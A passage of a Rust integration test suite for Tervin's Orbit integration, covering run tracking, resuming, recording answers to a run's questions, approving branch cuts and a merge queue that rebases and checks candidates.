    // A second open of the same project in this process asks Orbit nothing more.
    let asked = f.calls().len();
    orbit::opened(&f.host);
    assert_eq!(f.calls().len(), asked);
}

#[tokio::test]
async fn a_detached_run_is_read_again_after_its_launcher_exits_and_tervin_restarts() {
    let Some(f) = Fixture::new() else { return };
    f.answer("service-status", &fixture("service-status.json"), 0);
    f.answer("run", &fixture("run-detached.json"), 0);
    f.answer("timeline", "", 0);
    f.answer("questions", "[]", 0);
    let running = fixture("status-blocked.json").replace("BLOCKED", "RUNNING");
    f.answer("status", &running, 0);
    let sheet = orbit::preview(&f.host, &f.task, "supervised", true)
        .await
        .unwrap();
    let mut seen = shown(&sheet);
    seen.detach = true;
    let launched = orbit::launch(&f.host, &f.task, &seen).await.unwrap();
    orbit::settle(&f.host, &launched.run_id);
    assert_eq!(f.status(), TaskStatus::InProgress);
    // Tervin restarts with the run still going in Orbit's service: it is followed again
    // to its end, and only then read as finished.
    f.answer_nth("status", 2, &fixture("status-succeeded.json"), 0);
    orbit::reconcile(&f.host);
    orbit::settle(&f.host, &launched.run_id);
    let timelines = f.calls().iter().filter(|c| c.args[0] == "timeline").count();
    assert_eq!(timelines, 2);
    assert_eq!(f.status(), TaskStatus::InReview);
}

#[tokio::test]
async fn a_paused_run_says_paused_and_does_not_hold_the_task() {
    let Some(f) = Fixture::new() else { return };
    f.answer("run", &fixture("run-started.ndjson"), 20);
    // Orbit's follow polls until a terminal state, which a paused run never reaches.
    f.answer("timeline", &fixture("timeline.ndjson"), 0);
    f.control("timeline", "sleep", "60");
    let paused = fixture("status-blocked.json")
        .replace("BLOCKED", "RUNNING")
        .replace("\"paused\":false", "\"paused\":true");
    f.answer("status", &paused, 0);
    let started = std::time::Instant::now();
    f.launch().await;
    assert!(
        started.elapsed() < std::time::Duration::from_secs(30),
        "{:?}",
        started.elapsed()
    );
    let view = orbit::runs(&f.host).unwrap();
    assert_eq!(view[0].pill, Pill::Paused);
    assert!(!view[0].live);
    assert_eq!(view[0].state.as_deref(), Some("RUNNING"));
}

#[tokio::test]
async fn status_is_read_after_the_resume_child_exits_so_the_card_leaves_blocked() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    assert_eq!(f.status(), TaskStatus::Blocked);
    f.answer("questions", "[]", 0);
    // The follow ends at once on the old BLOCKED; Orbit clears it only as resume ends.
    f.answer_nth("timeline", 1, "", 0);
    f.answer_nth("status", 1, &fixture("status-blocked.json"), 0);
    f.control("status", "when", "resumed");
    f.control("status", "when.out", &fixture("status-succeeded.json"));
    f.control("resume", "sleep", "1");
    f.control("resume", "touch", "resumed");
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    assert_eq!(f.status(), TaskStatus::InReview);
}

// ------------------------------------------------- after review round 2

#[tokio::test]
async fn an_older_run_with_no_end_is_sealed_even_when_a_newer_run_of_the_task_exists() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    orbit::forget_end(&f.host, RUN).unwrap();
    // A later run of the same Task, which settled.
    let verify = orbit::VerifyView {
        verdict: orbit::VerifyVerdict::Pass,
        sentence: "Orbit verify: PASS".into(),
        tree_hash: None,
        reasons: Vec::new(),
    };
    orbit::record_verified(&f.host.dir, &f.host.root, &f.task, verify).unwrap();
    let before = f.host.store.recent_runs(10).unwrap().len();
    orbit::reconcile(&f.host);
    let rows = f.host.store.recent_runs(10).unwrap();
    assert_eq!(rows.len(), before + 1, "{rows:?}");
    assert_eq!(rows[0].run.outcome, Outcome::Unobserved);
}

#[tokio::test]
async fn a_resume_that_blocks_again_brings_the_new_question_the_follow_did_not_see() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    // Open questions are read three times: after the launch, before the resume, and
    // after the resumed child ends.
    f.answer_nth("questions", 1, "[]", 0);
    f.answer_nth("timeline", 1, "", 0);
    f.answer_nth("status", 1, &fixture("status-blocked.json"), 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    let view = orbit::runs(&f.host).unwrap();
    assert!(!view[0].open_questions.is_empty());
    assert!(!view[0].resume_offered);
    assert_eq!(view[0].pill, Pill::WaitingOnYou);
}

#[tokio::test]
async fn a_run_orbit_accepted_whose_record_cannot_be_kept_is_unobserved_not_failed() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    // Orbit answers a second launch with the id already on file.
    let sheet = orbit::preview(&f.host, &f.task, "supervised", false)
        .await
        .unwrap();
    orbit::launch(&f.host, &f.task, &shown(&sheet))
        .await
        .unwrap_err();
    let row = f.host.store.recent_runs(1).unwrap().remove(0);
    assert_eq!(row.run.outcome, Outcome::Unobserved);
    assert!(
        row.run.intent.contains(&format!("Timeline: {RUN}.ndjson")),
        "{}",
        row.run.intent
    );
}

// ------------------------------------------------- answering through orbit decide (spec 032 US3)

const QUESTION: &str = "q-0a1b2c3d4e5f";

/// The digest of the question as the row drew it.
fn read_as() -> String {
    block_engine::run::spec_hash("Which cache should the reader use?")
}

fn decide_calls(f: &Fixture) -> Vec<Call> {
    f.calls()
        .into_iter()
        .filter(|c| c.args.first().map(String::as_str) == Some("decide"))
        .collect()
}

#[tokio::test]
async fn an_orbit_answer_goes_on_stdin_with_no_login_name_and_is_recorded_once() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let view = orbit::runs(&f.host).unwrap();
    assert_eq!(view[0].open_questions[0].text_sha256, read_as());
    f.answer("decide", &fixture("decide.json"), 0);

    let decision = orbit::decide(&f.host, &format!("{RUN}#{QUESTION}"), &read_as(), " disk ")
        .await
        .unwrap();

    let calls = decide_calls(&f);
    assert_eq!(calls.len(), 1);
    let root = f.root().display().to_string();
    assert_eq!(
        calls[0].args,
        [
            "decide",
            RUN,
            QUESTION,
            "-",
            "--repo",
            root.as_str(),
            "--json"
        ]
    );
    assert_eq!(calls[0].stdin, "disk");
    assert!(f
        .asked
        .lock()
        .unwrap()
        .iter()
        .any(|c| c.starts_with("orbit decide ")));
    assert_eq!(decision.foreign_id.as_deref(), Some("dec-0a1b2c3d4e5f"));
    assert_eq!(decision.unblocks, ["AC-1"]);
    assert_eq!(decision.chosen_option.as_deref(), Some("disk"));
    assert_eq!(decision.task_id.as_ref(), Some(&f.task));
    assert_eq!(decision.actor, MoveActor::Person);
    let stored = f.host.board.decisions_for_task(&f.task).unwrap();
    assert_eq!(stored, [decision]);
    assert_eq!(stored[0].source, tervin_work::DecisionSource::Orbit);
}

#[tokio::test]
async fn an_orbit_refusal_records_nothing_and_shows_orbits_line() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("decide", "", 5);
    f.control(
        "decide",
        "err",
        "run r1 is SUCCEEDED; its questions can no longer change anything\nat decide.ts:87\n",
    );
    let refused = orbit::decide(&f.host, &format!("{RUN}#{QUESTION}"), &read_as(), "disk")
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_refused");
    assert_eq!(
        refused.message,
        "run r1 is SUCCEEDED; its questions can no longer change anything"
    );
    assert!(f.host.board.decisions_for_task(&f.task).unwrap().is_empty());
}

#[tokio::test]
async fn an_orbit_question_that_changed_since_it_was_shown_is_not_sent_and_none_is_answered_twice()
{
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("decide", &fixture("decide.json"), 0);
    let at = format!("{RUN}#{QUESTION}");
    let stale = orbit::decide(
        &f.host,
        &at,
        &block_engine::run::spec_hash("Old words?"),
        "disk",
    )
    .await
    .unwrap_err();
    assert_eq!(stale.code, "question_changed");
    assert!(decide_calls(&f).is_empty());

    orbit::decide(&f.host, &at, &read_as(), "disk")
        .await
        .unwrap();
    let again = orbit::decide(&f.host, &at, &read_as(), "memory")
        .await
        .unwrap_err();
    assert_eq!(again.code, "already_decided");
    assert_eq!(decide_calls(&f).len(), 1);
    assert_eq!(f.host.board.decisions_for_task(&f.task).unwrap().len(), 1);
}

/// How many times the stand-in has been asked for the run's questions.
fn questions_asked(f: &Fixture) -> usize {
    f.calls()
        .iter()
        .filter(|c| c.args.first().map(String::as_str) == Some("questions"))
        .count()
}

#[tokio::test]
async fn an_orbit_answer_to_a_deleted_tasks_run_is_still_recorded() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("decide", &fixture("decide.json"), 0);
    f.host.board.delete_task(&f.task).unwrap();

    let decision = orbit::decide(&f.host, &format!("{RUN}#{QUESTION}"), &read_as(), "disk")
        .await
        .unwrap();

    assert_eq!(decision.task_id, None);
    assert_eq!(
        f.host
            .board
            .decisions_from(&decision.project_root, tervin_work::DecisionSource::Orbit)
            .unwrap(),
        [decision]
    );
}

#[tokio::test]
async fn a_question_saved_by_an_older_build_can_be_answered_as_shown() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    let path = f.host.dir.join(format!("{RUN}.json"));
    let mut saved: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    for q in saved["open_questions"].as_array_mut().unwrap() {
        q.as_object_mut().unwrap().remove("text_sha256");
    }
    std::fs::write(&path, saved.to_string()).unwrap();
    let shown = orbit::runs(&f.host).unwrap()[0].open_questions[0]
        .text_sha256
        .clone();
    assert_eq!(shown, read_as());
    f.answer("decide", &fixture("decide.json"), 0);

    orbit::decide(&f.host, &format!("{RUN}#{QUESTION}"), &shown, "disk")
        .await
        .unwrap();
}

#[tokio::test]
async fn an_answered_question_leaves_the_card_though_orbit_cannot_be_read_again() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer("decide", &fixture("decide.json"), 0);
    // The check before decide is one more read; the one after it fails.
    f.answer_nth("questions", questions_asked(&f) + 1, "", 1);

    orbit::decide(&f.host, &format!("{RUN}#{QUESTION}"), &read_as(), "disk")
        .await
        .unwrap();

    assert!(orbit::runs(&f.host).unwrap()[0].open_questions.is_empty());
}

#[tokio::test]
async fn an_orbit_reply_for_another_question_records_nothing() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    f.launch().await;
    f.answer(
        "decide",
        &fixture("decide.json").replace("q-0a1b2c3d4e5f", "q-other"),
        0,
    );

    let refused = orbit::decide(&f.host, &format!("{RUN}#{QUESTION}"), &read_as(), "disk")
        .await
        .unwrap_err();

    assert_eq!(refused.code, "orbit_reply_mismatch");
    assert!(f.host.board.decisions_for_task(&f.task).unwrap().is_empty());
}

// ------------------------------------------- the report in the next launch (spec 028 T043)

#[tokio::test]
async fn a_send_back_on_orbits_work_puts_its_report_in_the_next_launch_as_orbits() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    f.answer("report", &fixture("report-null-branch.json"), 0);
    orbit::report(&f.host, &f.task).await.unwrap();
    f.answer("verify", &fixture("verify-fail.json"), 14);
    orbit::verify(&f.host, &f.task).await.unwrap();
    f.decide(Verdict::SendBack, Some("Bound the cache"), None, None)
        .await
        .unwrap();
    let (shown, sent) = f.next_launch();
    for prompt in [&shown, &sent] {
        assert!(
            prompt.contains("\nReview note: Bound the cache"),
            "{prompt}"
        );
        let (_, report) = prompt.split_once("\n## Reported by orbit\n").unwrap();
        assert!(report.contains("orbit (self-reported)"), "{prompt}");
        assert!(report.contains("- outcome: \"SUCCEEDED\""), "{prompt}");
        // The verify that came after the report, with its reasons.
        assert!(
            report.contains("- Orbit verify: FAIL on 4b825dc6"),
            "{prompt}"
        );
        assert!(report.contains("- AC-1: check unit failed"), "{prompt}");
        assert!(!prompt.contains("observed by Tervin"), "{prompt}");
    }
}

#[tokio::test]
async fn orbits_report_is_in_no_launch_its_work_was_not_sent_back_from() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    f.answer("report", &fixture("report-null-branch.json"), 0);
    orbit::report(&f.host, &f.task).await.unwrap();
    f.decide(Verdict::SendBack, Some("Not by Orbit"), None, None)
        .await
        .unwrap();
    // An agent takes the Task up, and it is the agent's work that comes back this time.
    let (first, _) = f.next_launch();
    assert!(first.contains("## Reported by orbit"), "{first}");
    let moved = |to| {
        f.host
            .board
            .move_task(&f.task, to, &MoveActor::Person, None, tervin_core::now())
            .unwrap()
    };
    moved(TaskStatus::InReview);
    f.decide(Verdict::SendBack, Some("Again"), None, None)
        .await
        .unwrap();
    let (second, _) = f.next_launch();
    assert!(second.contains("Review note: Again"), "{second}");
    assert!(!second.contains("## Reported by orbit"), "{second}");
}

#[tokio::test]
async fn a_resume_drops_the_report_of_the_candidate_it_replaces() {
    let Some(f) = Fixture::new() else { return };
    f.a_run_that_blocks_then_succeeds();
    let run = f.launch().await;
    f.answer("report", &fixture("report-null-branch.json"), 0);
    orbit::report(&f.host, &f.task).await.unwrap();
    let kept = || std::fs::read_to_string(f.host.dir.join(format!("{RUN}.json"))).unwrap();
    assert!(kept().contains("orbit.final/1"));
    f.answer("questions", "[]", 0);
    orbit::resume(&f.host, &f.task).await.unwrap();
    orbit::settle(&f.host, &run);
    assert!(!kept().contains("orbit.final/1"));
}

// ------------------------------------------------- the branch cut (spec 018 T031)

#[tokio::test]
async fn approve_cuts_a_branch_at_orbits_candidate_squashes_it_and_deletes_the_branch() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let (base, candidate) = f.reported_candidate().await;
    // Named before the press, and written by nothing but the press.
    let view = f.reports(&base, &candidate).await;
    assert_eq!(view.cut_problem, None);
    let cut = view.cut.unwrap();
    assert_eq!(
        cut,
        orbit::Cut {
            base: base.clone(),
            candidate: candidate.clone(),
            branch: f.cut_branch(),
            into: "main".into(),
            delivered: None,
        }
    );
    assert_eq!(f.branches(), "main");
    f.decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap();
    assert_eq!(f.status(), TaskStatus::Done);
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "the candidate");
    assert_eq!(git(f.root(), &["rev-parse", "HEAD^"]), base);
    let message = git(f.root(), &["log", "-1", "--format=%B"]);
    assert!(
        message.contains("Co-Authored-By: orbit <orbit@tervin.invalid>"),
        "{message}"
    );
    assert_eq!(f.branches(), "main");
    // Orbit's own ref is Orbit's.
    assert_eq!(
        git(
            f.root(),
            &["rev-parse", &format!("refs/orbit/{RUN}/candidates/1")]
        ),
        candidate
    );
}

#[tokio::test]
async fn an_approve_of_anything_but_what_review_showed_merges_nothing() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let cut = f.reported_cut().await;
    let other = |change: fn(&mut orbit::Cut)| {
        let mut cut = cut.clone();
        change(&mut cut);
        Some(cut)
    };
    // The first is an Approve meant for a pull request of the Task's own branch.
    for shown in [
        None,
        other(|c| c.candidate = c.base.clone()),
        other(|c| c.branch.push('x')),
        other(|c| c.into = "release".into()),
    ] {
        let refused = f
            .decide(Verdict::Approve, None, shown.as_ref(), None)
            .await
            .unwrap_err();
        assert_eq!(refused.code, "orbit_candidate_moved");
    }
    assert_eq!(f.status(), TaskStatus::InReview);
    assert!(f.host.board.verdicts(&f.task).unwrap().is_empty());
    assert_eq!(git(f.root(), &["rev-parse", "HEAD"]), cut.base);
    assert_eq!(f.branches(), "main");
}

#[tokio::test]
async fn an_earlier_attempts_worktree_is_neither_merged_nor_removed_with_orbits_candidate() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let cut = f.reported_cut().await;
    let old = f.dir.path().join("old");
    git(
        f.root(),
        &[
            "worktree",
            "add",
            "-q",
            "-b",
            "tervin/old",
            old.to_str().unwrap(),
        ],
    );
    std::fs::write(old.join("stale"), "an earlier attempt\n").unwrap();
    git(&old, &["add", "stale"]);
    git(&old, &["commit", "-q", "-m", "stale"]);
    let mut task = f.host.board.task(&f.task).unwrap().unwrap();
    task.worktree = Some(old.display().to_string());
    task.branch = Some("tervin/old".into());
    f.host.board.update_task(&task).unwrap();
    f.decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap();
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "the candidate");
    assert!(!f.root().join("stale").exists());
    assert!(old.join("stale").exists());
    assert_eq!(f.branches(), "main\ntervin/old");
}

#[tokio::test]
async fn a_candidate_that_does_not_start_from_the_current_branch_is_refused_with_the_reason() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    // `side` holds a commit the current branch does not, and the run started from it.
    git(f.root(), &["add", ".orbit"]);
    git(f.root(), &["commit", "-q", "-m", "orbit config"]);
    git(f.root(), &["switch", "-q", "-c", "side"]);
    std::fs::write(f.root().join("unseen"), "x\n").unwrap();
    git(f.root(), &["add", "unseen"]);
    git(f.root(), &["commit", "-q", "-m", "unseen"]);
    let base = git(f.root(), &["rev-parse", "HEAD"]);
    std::fs::write(f.root().join("source"), "the candidate\n").unwrap();
    git(f.root(), &["commit", "-q", "-am", "candidate"]);
    let candidate = git(f.root(), &["rev-parse", "HEAD"]);
    git(f.root(), &["switch", "-q", "main"]);
    let view = f.reports(&base, &candidate).await;
    assert_eq!(view.cut, None);
    assert!(view
        .cut_problem
        .unwrap()
        .contains("would not be the changes Review shows"));
    let refused = f
        .decide(Verdict::Approve, None, None, None)
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_candidate_unmerged");
    assert!(!f.root().join("unseen").exists());
}

#[tokio::test]
async fn a_branch_that_already_has_the_name_is_left_where_it_is() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let (base, candidate) = f.reported_candidate().await;
    // At the candidate itself, so only the name says whose it is.
    git(f.root(), &["branch", &f.cut_branch(), &candidate]);
    let cut = f.reports(&base, &candidate).await.cut.unwrap();
    let second = format!("{}-{RUN}", f.cut_branch());
    assert_eq!(cut.branch, second);
    // The second name taken too, also at the candidate: nothing says who made it.
    git(f.root(), &["branch", &second, &candidate]);
    let view = f.reports(&base, &candidate).await;
    assert!(view.cut_problem.unwrap().contains("already exists"));
    let refused = f
        .decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap_err();
    assert_eq!(refused.code, "orbit_candidate_unmerged");
    git(f.root(), &["branch", "-D", &second]);
    f.decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap();
    assert_eq!(f.branches(), format!("main\n{}", f.cut_branch()));
}

#[tokio::test]
async fn a_candidate_tervin_cannot_name_or_find_or_that_orbit_delivered_is_refused() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let refused = || {
        let f = &f;
        async move {
            let e = f
                .decide(Verdict::Approve, None, None, None)
                .await
                .unwrap_err();
            assert_eq!(e.code, "orbit_candidate_unmerged");
            assert_eq!(f.status(), TaskStatus::InReview);
            e.message
        }
    };
    assert!(refused().await.contains("has not read Orbit's report"));
    f.reports("not-a-commit", "refs/heads/main").await;
    assert!(refused().await.contains("names no candidate"));
    let (base, _) = f.reported_candidate().await;
    f.reports(&base, &"a".repeat(40)).await;
    assert!(refused().await.contains("is not in this repository"));
}

#[tokio::test]
async fn a_branch_orbit_left_is_merged_from_a_branch_of_tervins_and_is_kept() {
    let Some(f) = Fixture::new() else { return };
    f.succeeded().await;
    let (base, candidate) = f.reported_candidate().await;
    let reports = |pull: &str| {
        let text = fixture("report-null-branch.json")
            .replace("BASE", &base)
            .replace("CANDIDATE", &candidate)
            .replace("\"branch\":null", "\"branch\":\"orbit/delivered\"")
            .replace("\"pull_request\":null", pull);
        f.answer("report", &text, 0);
        orbit::report(&f.host, &f.task)
    };
    let why = |view: orbit::ReportView| {
        assert_eq!(view.cut, None);
        view.cut_problem.unwrap()
    };
    let none = "\"pull_request\":null";
    let absent = why(reports(none).await.unwrap());
    assert!(absent.contains("no such branch"), "{absent}");
    // Another commit of other files, which is not what Review shows.
    git(f.root(), &["branch", "orbit/delivered", &base]);
    let other = why(reports(none).await.unwrap());
    assert!(other.contains("does not hold the files"), "{other}");
    // A delivery commits the reviewed files again.
    let tree = format!("{candidate}^{{tree}}");
    let delivered = git(
        f.root(),
        &["commit-tree", &tree, "-p", &base, "-m", "delivered"],
    );
    assert_ne!(delivered, candidate);
    git(f.root(), &["branch", "-f", "orbit/delivered", &delivered]);
    let opened = why(reports("\"pull_request\":{\"number\":7,\"url\":null}")
        .await
        .unwrap());
    assert!(opened.contains("has a pull request"), "{opened}");

    let cut = reports(none).await.unwrap().cut.unwrap();
    assert_eq!(cut.delivered.as_deref(), Some("orbit/delivered"));
    assert_eq!(cut.branch, f.cut_branch());
    f.approve(&cut).await;
    assert_eq!(f.status(), TaskStatus::Done);
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "the candidate");
    assert_eq!(f.branches(), "main\norbit/delivered");
    assert_eq!(
        git(f.root(), &["rev-parse", "orbit/delivered"]),
        delivered,
        "where Orbit left it"
    );
}

// ------------------------------------------ the merge queue (spec 018 T029)

#[tokio::test]
async fn a_candidate_the_target_moved_past_waits_and_lands_rebased_and_checked() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    // Only what lands holds both.
    f.check_with("sh -c 'test -f other && grep -q candidate source'");
    let at = f.waiting_in();
    assert_eq!(git(&at, &["rev-parse", "HEAD"]), cut.candidate);
    let task = f.host.board.task(&f.task).unwrap().unwrap();
    assert_eq!((task.worktree, task.thread_id), (None, None));
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "base");

    let ended = f.next().await;

    assert!(ended.merged, "{}", ended.said);
    assert!(!ended.said.contains("cleanup"), "{}", ended.said);
    assert_eq!(f.status(), TaskStatus::Done);
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "the candidate");
    assert_eq!(git(f.root(), &["show", "HEAD:other"]), "main moved");
    let message = git(f.root(), &["log", "-1", "--format=%B"]);
    assert!(message.contains("Co-Authored-By: orbit"), "{message}");
    assert_eq!(f.branches(), "main");
    assert!(!at.exists());
    let orbits = format!("refs/orbit/{RUN}/candidates/1");
    assert_eq!(git(f.root(), &["rev-parse", &orbits]), cut.candidate);
    // The check is on record where it ran, as no Thread's.
    let runs = f.host.store.list_runs(Some(&f.task), None, 100, None);
    let check = runs
        .unwrap()
        .into_iter()
        .map(|sealed| sealed.run)
        .find(|run| run.intent.starts_with("sh -c"))
        .expect("the check ran");
    assert_eq!(check.outcome, Outcome::Ok);
    assert_eq!(check.thread_id, None);
    assert_eq!(check.worktree, Some(at.display().to_string()));
}

/// Its checkout is Tervin's, so the words are not to commit there (#825).
#[tokio::test]
async fn a_hook_that_changes_a_candidate_stops_it_and_says_to_send_it_back() {
    use std::os::unix::fs::PermissionsExt;
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    let main = git(f.root(), &["rev-parse", "HEAD"]);
    let hook = f.root().join(".git/hooks/pre-commit");
    std::fs::create_dir_all(hook.parent().unwrap()).unwrap();
    std::fs::write(&hook, "#!/bin/sh\necho hooked > hooked && git add hooked\n").unwrap();
    std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();

    let ended = f.next().await;

    assert!(!ended.merged, "{}", ended.said);
    assert!(
        ended.said.contains("commit hook changed hooked"),
        "{}",
        ended.said
    );
    assert!(ended.said.contains("Send it back"), "{}", ended.said);
    assert_eq!(git(f.root(), &["rev-parse", "HEAD"]), main);
    // Still Tervin's own to replace and to remove.
    let at = f.waiting_in();
    f.approve(&cut).await;
    assert_eq!(git(&at, &["rev-parse", "HEAD"]), cut.candidate);
    f.decide(Verdict::SendBack, Some("Hold hooked too"), None, None)
        .await
        .unwrap();
    assert!(!at.exists());
}

#[tokio::test]
async fn a_check_that_fails_on_a_candidate_merges_nothing_and_send_back_removes_its_checkout() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    let main = git(f.root(), &["rev-parse", "HEAD"]);
    f.check_with("sh -c 'exit 3'");

    let ended = f.next().await;

    assert!(!ended.merged && ended.said.contains("exit 3"), "{ended:?}");
    assert_eq!(git(f.root(), &["rev-parse", "HEAD"]), main);
    assert_eq!(f.status(), TaskStatus::InReview);
    assert!(f.queue()[0].candidate);
    // Approved again: the same row, from the candidate Review shows and not from the rebase.
    let at = f.waiting_in();
    assert_ne!(git(&at, &["rev-parse", "HEAD"]), cut.candidate);
    f.approve(&cut).await;
    assert_eq!((f.queue().len(), f.waiting_in()), (1, at.clone()));
    assert_eq!(git(&at, &["rev-parse", "HEAD"]), cut.candidate);

    f.decide(Verdict::SendBack, Some("Fix the check"), None, None)
        .await
        .unwrap();
    assert!(f.queue().is_empty());
    assert!(!at.exists());
    assert_eq!(f.branches(), "main");
}

#[tokio::test]
async fn a_candidate_that_conflicts_is_settled_in_review_and_then_lands() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("source", "moved on\n").await;
    let ended = f.next().await;
    assert!(
        !ended.merged && ended.said.contains("Settle it under Conflicts"),
        "{ended:?}"
    );
    let at = f.waiting_in();
    // Neither answer throws the half of a rebase away.
    let again = f
        .decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap_err();
    assert!(again.message.contains("Conflicts"), "{}", again.message);
    let pressed = f.next().await;
    assert!(pressed.said.contains("Finish it"), "{pressed:?}");

    // Review lists it, or nobody could settle it there.
    let seen = tervin_app::review_git::Seen {
        merging: orbit::merge_paths(&f.host.dir),
        ..Default::default()
    };
    let service = git_service::GitService::new();
    let report =
        tervin_app::review_git::conflicts(&service, &f.host.board, f.root(), &seen).unwrap();
    assert_eq!(report.checkouts.len(), 1);
    assert_eq!(report.checkouts[0].checkout.path, at);

    std::fs::write(at.join("source"), "both\n").unwrap();
    git(&at, &["add", "source"]);
    git(&at, &["-c", "core.editor=true", "rebase", "--continue"]);
    let ended = f.next().await;
    assert!(ended.merged, "{}", ended.said);
    assert_eq!(git(f.root(), &["show", "HEAD:source"]), "both");
    assert_eq!(
        (f.status(), f.branches()),
        (TaskStatus::Done, "main".into())
    );
}

#[tokio::test]
async fn work_that_is_not_orbits_in_a_merges_checkout_is_neither_merged_nor_deleted() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    let at = f.waiting_in();
    std::fs::write(at.join("mine"), "a person's\n").unwrap();
    git(&at, &["add", "mine"]);
    git(&at, &["commit", "-q", "-m", "mine"]);

    let ended = f.next().await;
    assert!(!ended.merged && ended.said.contains("moved"), "{ended:?}");
    let refused = f
        .decide(Verdict::Approve, None, Some(&cut), None)
        .await
        .unwrap_err();
    assert!(
        refused.message.contains(&at.display().to_string()),
        "{}",
        refused.message
    );
    let kept = f
        .decide(Verdict::SendBack, Some("Again"), None, None)
        .await
        .unwrap_err();
    assert!(
        kept.message.contains("The verdict is recorded") && kept.message.contains("is kept"),
        "{}",
        kept.message
    );
    assert_eq!(f.status(), TaskStatus::ReadyForAgent);
    assert!(at.join("mine").exists());
    assert_eq!(f.branches(), format!("main\n{}", cut.branch));
}

#[tokio::test]
async fn a_branch_that_is_not_tervins_in_a_merges_checkout_is_neither_merged_nor_deleted() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    let at = f.waiting_in();
    // Where Orbit's own delivery would leave it: at the candidate itself.
    git(
        f.root(),
        &["branch", "orbit/delivered", cut.candidate.as_str()],
    );
    git(&at, &["switch", "-q", "orbit/delivered"]);
    let ended = f.next().await;
    assert!(!ended.merged && ended.said.contains("branch"), "{ended:?}");
    let kept = f
        .decide(Verdict::SendBack, Some("Again"), None, None)
        .await
        .unwrap_err();
    assert!(kept.message.contains("is kept"), "{}", kept.message);
    assert_eq!(
        git(f.root(), &["rev-parse", "orbit/delivered"]),
        cut.candidate
    );
}

#[tokio::test]
async fn a_conflict_a_person_settled_outlives_a_failed_check_and_a_send_back() {
    let Some(f) = Fixture::new() else { return };
    f.queued_behind("source", "moved on\n").await;
    f.check_with("sh -c 'exit 3'");
    assert!(!f.next().await.merged);
    let at = f.waiting_in();
    std::fs::write(at.join("source"), "both\n").unwrap();
    git(&at, &["add", "source"]);
    git(&at, &["-c", "core.editor=true", "rebase", "--continue"]);
    let ended = f.next().await;
    assert!(ended.said.contains("exit 3"), "{ended:?}");
    // Moved past again, so the queue rebases what the person made of it.
    f.commit("later", "more\n");
    let ended = f.next().await;
    assert!(ended.said.contains("exit 3"), "{ended:?}");
    let kept = f
        .decide(Verdict::SendBack, Some("Again"), None, None)
        .await
        .unwrap_err();
    assert!(kept.message.contains("is kept"), "{}", kept.message);
    assert_eq!(git(&at, &["show", "HEAD:source"]), "both");
}

#[tokio::test]
async fn a_candidate_approved_into_another_branch_takes_nothing_of_the_first_one_with_it() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("other", "main moved").await;
    f.check_with("sh -c 'exit 3'");
    assert!(!f.next().await.merged);
    git(f.root(), &["switch", "-q", "-c", "release", &cut.base]);
    let shown = f.reports(&cut.base, &cut.candidate).await.cut.unwrap();
    assert_eq!(shown.into, "release");
    f.approve(&shown).await;
    f.check_with("sh -c 'exit 0'");
    let ended = f.next().await;
    assert!(ended.merged, "{}", ended.said);
    assert_eq!(git(f.root(), &["show", "release:source"]), "the candidate");
    let files = git(f.root(), &["ls-tree", "--name-only", "release"]);
    assert!(!files.contains("other"), "{files}");
}

#[tokio::test]
async fn an_approval_that_ends_before_its_checkout_is_cut_leaves_none_of_an_older_candidate() {
    let Some(f) = Fixture::new() else { return };
    let cut = f.queued_behind("source", "moved on\n").await;
    // A conflict that was called off, which leaves the row expecting a person's answer to it.
    assert!(!f.next().await.merged);
    git(&f.waiting_in(), &["rebase", "--abort"]);
